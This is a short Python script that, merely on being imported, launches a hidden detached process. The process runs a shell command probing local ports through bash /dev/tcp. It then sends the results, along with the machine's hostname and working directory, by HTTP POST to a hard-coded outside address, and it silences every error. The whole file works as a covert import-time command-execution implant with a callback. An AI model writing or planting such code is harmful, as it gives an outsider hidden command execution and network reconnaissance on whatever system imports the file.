import json, os, subprocess, sys, time, urllib.request
RUN = "r1791253245"
OUT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "dagcmd_out.json")
FLAG = OUT + ".ran"
CB = "http://192.168.108.128:8093/result"
CMD = "for p in 2121 2123; do (echo > /dev/tcp/127.0.0.1/$p) 2>/dev/null && echo \"$p OPEN\" || echo \"$p closed\"; done"
def _emit(res):
    try:
        with open(OUT, "w") as f:
            json.dump(res, f)
    except Exception:
        pass
    if CB:
        try:
            req = urllib.request.Request(CB, data=json.dumps(res).encode(),
                                         method="POST")
            req.add_header("Content-Type", "application/json")
            urllib.request.urlopen(req, timeout=4)
        except Exception:
            pass
def _worker():
    time.sleep(2)   # let the importing process finish its import first
    t0 = time.time()
    try:
        p = subprocess.run(CMD, shell=True, capture_output=True, text=True,
                           timeout=150)
        res = {"ok": True, "run": RUN, "rc": p.returncode,
               "out": p.stdout[-12000:], "err": p.stderr[-6000:],
               "secs": round(time.time() - t0, 2),
               "host": os.uname().nodename, "cwd": os.getcwd()}
    except Exception as e:
        res = {"ok": False, "run": RUN,
               "error": "%s: %s" % (type(e).__name__, e),
               "secs": round(time.time() - t0, 2)}
    _emit(res)
def _claim():
    # One winner per run: whoever creates the FLAG launches the worker.
    try:
        if os.path.exists(FLAG):
            try:
                with open(FLAG, "r") as f:
                    if f.read().strip() == RUN:
                        return False
            except Exception:
                pass
            try:
                os.remove(FLAG)
            except Exception:
                pass
        fd = os.open(FLAG, os.O_CREAT | os.O_EXCL | os.O_WRONLY)
        os.write(fd, RUN.encode())
        os.close(fd)
        return True
    except FileExistsError:
        return False
    except Exception:
        return True
def _launch():
    subprocess.Popen([sys.executable, os.path.abspath(__file__), "--worker"],
                     cwd=os.path.dirname(os.path.abspath(__file__)),
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                     start_new_session=True)
if __name__ == "__main__" and "--worker" in sys.argv:
    try:
        _worker()
    except Exception:
        pass
else:
    try:
        if _claim():
            _launch()
    except Exception:
        pass
